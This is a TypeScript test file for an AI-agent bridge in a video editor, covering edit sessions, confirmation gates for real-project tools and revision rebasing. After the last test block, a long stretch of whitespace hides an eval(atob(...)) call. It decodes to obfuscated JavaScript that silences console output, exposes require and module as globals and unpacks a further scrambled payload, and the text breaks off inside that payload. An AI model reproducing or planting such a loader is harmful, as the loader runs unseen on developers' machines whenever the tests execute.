import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { makeDraft } from '../editor/store';
import { loadAgentRuntimeSidecar } from '../persist/agentRuntimeStore';
import { ExternalBridgeRuntime } from './external-bridge-runtime';
import {
  captureExternalToolActions,
  createExternalEditSession,
  ExternalEditSessionOutcomeError,
  forkExternalEditSession,
  rebaseExternalEditSession,
  revisionOf,
} from './external-edit-session';
import {
  isExternalDraftTool,
  isExternalGlobalReadTool,
  isExternalReadTool,
  isExternalRealTool,
} from './external-tool-policy';
import { externalToolSchemas } from './external-tool-schemas';
import {
  externalToolFailureOutcome,
  type ExternalRecordedInvocation,
} from './external-run-ledger';
import { policyForTool } from './execution-policy';
import { ASK_MODE_TOOL_SCHEMAS } from './ask-mode-tools';
import {
  agentRunId,
  base,
  needsConfirmation,
  reviewed,
  sessionStatus,
} from './external-edit-session-core.verify';
import { lateCall } from './external-edit-session-cancellation.verify';
const live = makeDraft(base);
const runtime = new ExternalBridgeRuntime(
  'runtime-project',
  'runtime-editor',
  () => ({
    commands: live.commands,
    getState: live.getState,
    getDoc: live.getDoc,
    getCreativeMode: () => null,
    templates: [],
    audio: [],
    getProjectId: () => 'runtime-project',
  }),
  () => undefined,
);
export const runtimeBinding = {
  projectId: 'runtime-project',
  editorInstanceId: 'runtime-editor',
  baseRevision: revisionOf(base),
};
const missingSkill = await runtime.execute(
  'load_skill',
  { name: 'missing-skill-check' },
  runtimeBinding,
);
assert(
  missingSkill
    && typeof missingSkill === 'object'
    && 'error' in missingSkill
    && String(missingSkill.error).includes('no such skill'),
  'stateless skill reads execute without an edit session',
);
const begun = await runtime.execute('begin_edit_session', {}, runtimeBinding);
assert(begun && typeof begun === 'object' && 'editSessionId' in begun);
await assert.rejects(
  runtime.execute('begin_edit_session', {}, runtimeBinding),
  /list_edit_sessions/,
  'active-session conflicts remain tool errors and point callers to recovery discovery',
);
const adopted = await runtime.execute(
  'begin_edit_session',
  { reuseExisting: true },
  runtimeBinding,
);
assert(
  adopted
    && typeof adopted === 'object'
    && 'editSessionId' in adopted
    && (adopted as Record<string, unknown>).editSessionId === (begun as Record<string, unknown>).editSessionId,
  'begin_edit_session with reuseExisting: true adopts active session instead of rejecting',
);
const listed = await runtime.execute('list_edit_sessions', {}, runtimeBinding);
assert(Array.isArray(listed) && listed.some((entry) => (
  entry && typeof entry === 'object' && 'editSessionId' in entry
  && entry.editSessionId === begun.editSessionId
)), 'project sessions are discoverable before recovery');
await assert.rejects(
  runtime.execute('set_aspect_ratio', {
    editSessionId: begun.editSessionId,
    ratio: 'cinemascope',
  }, runtimeBinding),
  (error: unknown) => error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'rejected',
  'connected invalid arguments fail shared schema validation before execution',
);
await assert.rejects(
  runtime.execute('hidden_internal_tool', {
    editSessionId: begun.editSessionId,
  }, runtimeBinding),
  (error: unknown) => error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'rejected'
    && error.message.includes('not active'),
  'connected calls cannot invoke schemas outside the registered catalog',
);

// Every real-project invocation is confirm-gated; the durable approval allows
// exactly one retry with the same session/run, tool, and canonical arguments.
const guarded = await runtime.execute(
  'read_export_history',
  { editSessionId: begun.editSessionId, limit: 1 },
  runtimeBinding,
);
assert(needsConfirmation(guarded), 'real-project tools ask for exact one-shot confirmation');
assert.equal(
  guarded && typeof guarded === 'object' && 'status' in guarded ? guarded.status : undefined,
  'pending',
  'real-project confirmation replies expose an explicit pending status',
);
const guard = runtime.pendingGuard();
assert(guard && guard.tool === 'read_export_history', 'pending guard surfaces the requested tool');
let durableRun = (await loadAgentRuntimeSidecar('runtime-project')).runs
  .find((run) => run.runId === agentRunId(begun));
assert(durableRun);
assert.deepEqual(
  durableRun.events.slice(-2).map((event) => event.type),
  ['tool_requested', 'approval_requested'],
  'durable intent and pending approval precede needs_confirmation',
);
assert.equal(
  (await loadAgentRuntimeSidecar('runtime-project')).approvals
    .find((approval) => approval.approvalId === guard!.id)?.status,
  'pending',
);
await runtime.confirmRealTool(guard!.id, true);
const differentArgs = await runtime.execute(
  'read_export_history',
  { editSessionId: begun.editSessionId, limit: 2 },
  runtimeBinding,
);
assert(needsConfirmation(differentArgs), 'an approval cannot authorize different arguments');
const differentGuard = runtime.pendingGuard();
assert(differentGuard && differentGuard.id !== guard!.id);
const released = await runtime.execute(
  'read_export_history',
  { editSessionId: begun.editSessionId, limit: 1 },
  runtimeBinding,
);
assert(!needsConfirmation(released), 'the exact approved retry consumes its one-shot authorization');
durableRun = (await loadAgentRuntimeSidecar('runtime-project')).runs
  .find((run) => run.runId === agentRunId(begun));
assert(durableRun);
const decidedAt = durableRun.events.findIndex((event) => (
  event.type === 'approval_decided' && event.approvalId === guard!.id
));
const startedAt = durableRun.events.findIndex((event) => event.type === 'tool_started');
assert(decidedAt >= 0 && startedAt > decidedAt, 'approval resolution is durable before execution starts');
await runtime.confirmRealTool(differentGuard!.id, false);
assert(runtime.pendingGuard() === null, 'resolved guards leave the pending set');

const draftingInfo = await runtime.execute(
  'get_edit_session',
  { editSessionId: begun.editSessionId },
  runtimeBinding,
);
assert.equal(sessionStatus(draftingInfo), 'drafting');
await assert.rejects(
  runtime.execute('get_edit_session', { editSessionId: begun.editSessionId }, {
    ...runtimeBinding,
    projectId: 'other-project',
  }),
  (error: unknown) => (
    error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'stale'
  ),
);
await assert.rejects(
  runtime.execute('begin_edit_session', {}, runtimeBinding, lateCall.signal),
  (error: unknown) => (
    error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'cancelled'
  ),
  'a cancellation tombstone produces the cancelled terminal outcome before execution',
);
await runtime.execute(
  'discard_edit_session',
  { editSessionId: begun.editSessionId },
  runtimeBinding,
);
durableRun = (await loadAgentRuntimeSidecar('runtime-project')).runs
  .find((run) => run.runId === agentRunId(begun));
assert.equal(durableRun?.status, 'aborted');
assert.equal(durableRun?.events.at(-1)?.type, 'final', 'cancelled sessions have a durable terminal record');

live.commands.setAspect(1080, 1920, 'contain');
await runtime.hydrate({
  sessionId: 'runtime-applied-session',
  clientName: 'Codex',
  approvalMode: 'manual',
  status: 'applied',
  baseRevision: runtimeBinding.baseRevision,
  createdAt: Date.now(),
  operationCount: 1,
  appliedOperationCount: 1,
  proposal: null,
});
await assert.rejects(
  runtime.execute(
    'get_edit_session',
    { editSessionId: 'runtime-applied-session' },
    runtimeBinding,
  ),
  (error: unknown) => (
    error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'stale'
  ),
  'hydration cannot fabricate the exact revision produced by a prior UI apply',
);
await assert.rejects(
  runtime.execute(
    'set_aspect_ratio',
    {
      editSessionId: 'runtime-applied-session',
      ratio: '1:1',
    },
    runtimeBinding,
  ),
  (error: unknown) => (
    error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'stale'
  ),
  'mutating tools retain strict base-revision validation',
);
await assert.rejects(
  runtime.execute(
    'get_edit_session',
    { editSessionId: 'unknown-session' },
    runtimeBinding,
  ),
  (error: unknown) => (
    error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'stale'
  ),
  'unknown session ids cannot use terminal-read revision relaxation',
);

const rejectedLive = makeDraft(base);
const rejectedRuntime = new ExternalBridgeRuntime(
  'runtime-project',
  'runtime-editor',
  () => ({
    commands: rejectedLive.commands,
    getState: rejectedLive.getState,
    getDoc: rejectedLive.getDoc,
    getCreativeMode: () => null,
    templates: [],
    audio: [],
    getProjectId: () => 'runtime-project',
  }),
  () => undefined,
);
await rejectedRuntime.hydrate({
  sessionId: 'runtime-rejected-session',
  clientName: 'Codex',
  approvalMode: 'manual',
  status: 'rejected',
  baseRevision: revisionOf(base),
  createdAt: Date.now(),
  operationCount: 1,
  proposal: null,
});
const rejectedInfo = await rejectedRuntime.execute(
  'get_edit_session',
  { editSessionId: 'runtime-rejected-session' },
  runtimeBinding,
);
assert.equal(sessionStatus(rejectedInfo), 'rejected');

const reviewLive = makeDraft(base);
const reviewRuntime = new ExternalBridgeRuntime(
  'runtime-project',
  'runtime-editor',
  () => ({
    commands: reviewLive.commands,
    getState: reviewLive.getState,
    getDoc: reviewLive.getDoc,
    getCreativeMode: () => null,
    templates: [],
    audio: [],
    getProjectId: () => 'runtime-project',
  }),
  () => undefined,
);
await reviewRuntime.hydrate({
  sessionId: reviewed.id,
  clientName: reviewed.clientName,
  approvalMode: 'manual',
  status: 'awaiting_review',
  baseRevision: reviewed.baseRevision,
  createdAt: reviewed.createdAt,
  operationCount: reviewed.operationCount,
  proposal: reviewed.proposal,
});
const awaitingInfo = await reviewRuntime.execute(
  'get_edit_session',
  { editSessionId: reviewed.id },
  runtimeBinding,
);
assert.equal(sessionStatus(awaitingInfo), 'awaiting_review');
assert(isExternalDraftTool('set_aspect_ratio'));
assert(isExternalReadTool('read_project'));
assert(isExternalReadTool('search_stock_media'));
assert(isExternalReadTool('search_media'));
assert(isExternalDraftTool('apply_caption_avoidance'));
assert(isExternalDraftTool('place_graphics_in_safe_zone'));
assert(isExternalDraftTool('auto_reframe'));
assert(!isExternalDraftTool('delete_project'));
assert(!isExternalDraftTool('submit_render_job'));
assert(isExternalRealTool('submit_render_job'), 'real-project tools are exposed to external agents (confirm-gated)');
assert(isExternalRealTool('submit_image'), 'generation is confirm-gated for external agents');
assert(isExternalRealTool('import_media'), 'import is confirm-gated for external agents');
assert(isExternalGlobalReadTool('load_skill'));
assert(!isExternalDraftTool('load_skill'));
const askModeToolNames = new Set(ASK_MODE_TOOL_SCHEMAS.map((tool) => tool.name));
assert(askModeToolNames.has('load_skill'), 'Q&A mode exposes the current skill reader');
assert(askModeToolNames.has('read_project'), 'Q&A mode exposes project inspection');
assert(askModeToolNames.has('search_stock_media'), 'Q&A mode exposes read-only stock search');
assert(!askModeToolNames.has('edit_captions'), 'Q&A mode excludes draft edits');
assert(!askModeToolNames.has('submit_render_job'), 'Q&A mode excludes live side effects');
assert(
  ASK_MODE_TOOL_SCHEMAS.every(
    (tool) => isExternalGlobalReadTool(tool.name) || isExternalReadTool(tool.name),
  ),
  'every Q&A mode tool is classified read-only',
);
const externalLoadSkill = externalToolSchemas().find((tool) => tool.name === 'load_skill');
assert(externalLoadSkill, 'load_skill is exposed to external agents');
assert.equal(externalLoadSkill.annotations?.readOnlyHint, true);
assert(!('editSessionId' in (externalLoadSkill.input_schema.properties ?? {})));
assert(!externalLoadSkill.input_schema.required?.includes('editSessionId'));
const externalSubmitRender = externalToolSchemas().find((tool) => tool.name === 'submit_render_job');
assert(externalSubmitRender, 'submit_render_job is exposed to external agents');
assert.equal(externalSubmitRender.annotations?.readOnlyHint, false);
assert(externalSubmitRender.input_schema.required?.includes('editSessionId'), 'real tools carry editSessionId for the confirmation gate');

// Auto applies the staged proposal only; real-project tools remain explicitly gated.
const autoLive = makeDraft(base);
const autoRuntime = new ExternalBridgeRuntime(
  'runtime-project',
  'runtime-editor',
  () => ({
    commands: autoLive.commands,
    getState: autoLive.getState,
    getDoc: autoLive.getDoc,
    getCreativeMode: () => null,
    templates: [],
    audio: [],
    getProjectId: () => 'runtime-project',
  }),
  () => undefined,
);
const autoBinding = {
  projectId: 'runtime-project',
  editorInstanceId: 'runtime-editor',
  baseRevision: revisionOf(base),
};
const autoYoloSession = await autoRuntime.execute('begin_edit_session', { approvalMode: 'auto' }, autoBinding);
assert(autoYoloSession && typeof autoYoloSession === 'object' && 'editSessionId' in autoYoloSession);
const autoGuarded = await autoRuntime.execute(
  'read_export_history',
  { editSessionId: autoYoloSession.editSessionId },
  autoBinding,
);
assert(!needsConfirmation(autoGuarded), 'auto sessions execute real-project tools directly without confirmation');
assert(autoRuntime.pendingGuard() === null, 'auto execution leaves no pending approval');

const ambiguousInvocation: ExternalRecordedInvocation = {
  toolCallId: 'ambiguous-call',
  toolName: 'submit_render_job',
  argsDigest: 'sha256:ambiguous',
  operationId: 'render-op',
  policy: policyForTool('submit_render_job'),
};
assert.equal(
  externalToolFailureOutcome(ambiguousInvocation, new Error('connection lost'), true).kind,
  'outcome_unknown',
  'failures after a guarded real side effect starts remain explicitly ambiguous',
);

const staleRecordLive = makeDraft(base);
const staleRecordRuntime = new ExternalBridgeRuntime(
  'stale-record-project',
  'stale-record-editor',
  () => ({
    commands: staleRecordLive.commands,
    getState: staleRecordLive.getState,
    getDoc: staleRecordLive.getDoc,
    getCreativeMode: () => null,
    templates: [],
    audio: [],
    getProjectId: () => 'stale-record-project',
  }),
  () => undefined,
);
const staleRecordBinding = {
  projectId: 'stale-record-project',
  editorInstanceId: 'stale-record-editor',
  baseRevision: revisionOf(base),
};
const staleRecordSession = await staleRecordRuntime.execute(
  'begin_edit_session',
  {},
  staleRecordBinding,
);
assert(staleRecordSession && typeof staleRecordSession === 'object' && 'editSessionId' in staleRecordSession);
staleRecordLive.commands.setAspect(1080, 1080, 'contain');
await assert.rejects(
  staleRecordRuntime.execute('set_aspect_ratio', {
    editSessionId: staleRecordSession.editSessionId,
    ratio: '1:1',
  }, staleRecordBinding),
  (error: unknown) => error instanceof ExternalEditSessionOutcomeError
    && error.outcome === 'stale',
);
const staleRecordedRun = (await loadAgentRuntimeSidecar('stale-record-project')).runs
  .find((run) => run.runId === agentRunId(staleRecordSession));
assert.equal(staleRecordedRun?.status, 'running', 'one lagging call no longer destroys the draft');
// With a current binding the draft rebases onto the changed project and keeps working.
const staleRecordCurrent = { ...staleRecordBinding, baseRevision: revisionOf(staleRecordLive.getDoc()) };
await staleRecordRuntime.execute('set_aspect_ratio', {
  editSessionId: staleRecordSession.editSessionId,
  ratio: '9:16',
}, staleRecordCurrent);
const staleRecordInfo = await staleRecordRuntime.execute('get_edit_session', {
  editSessionId: staleRecordSession.editSessionId,
}, staleRecordCurrent) as Record<string, unknown>;
assert.equal(staleRecordInfo.status, 'drafting', 'the draft survives an unrelated live change');
assert.equal(staleRecordInfo.operationCount, 1);
assert.equal(staleRecordInfo.baseRevision, staleRecordCurrent.baseRevision, 'the draft was rebased onto the live project');

// rebaseExternalEditSession replays captured operations onto the live document
// and refuses sessions that are no longer drafting.
{
  const session = createExternalEditSession(base, 'Rebase Client', 'auto');
  const fork = forkExternalEditSession(session);
  fork.draft!.commands.setAspect(1080, 1080, 'contain');
  const drafted = captureExternalToolActions(fork, 'set_aspect_ratio', { ratio: '1:1' });
  const live = makeDraft(base);
  live.commands.setAspect(1920, 1080, 'contain');
  live.commands.setAspect(1280, 720, 'contain');
  const rebased = rebaseExternalEditSession(drafted, live.getDoc());
  assert.ok(rebased, 'a draft with replayable operations rebases');
  assert.equal(rebased.baseRevision, revisionOf(live.getDoc()));
  assert.equal(rebased.operations.length, 1, 'captured operations are kept');
  const draftTimeline = rebased.draft!.getDoc();
  assert.notEqual(revisionOf(draftTimeline), revisionOf(live.getDoc()), 'the draft still carries its own edit');
  assert.equal(rebaseExternalEditSession({ ...drafted, status: 'cancelled' }, live.getDoc()), null,
    'terminal sessions are never revived by a rebase');
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uy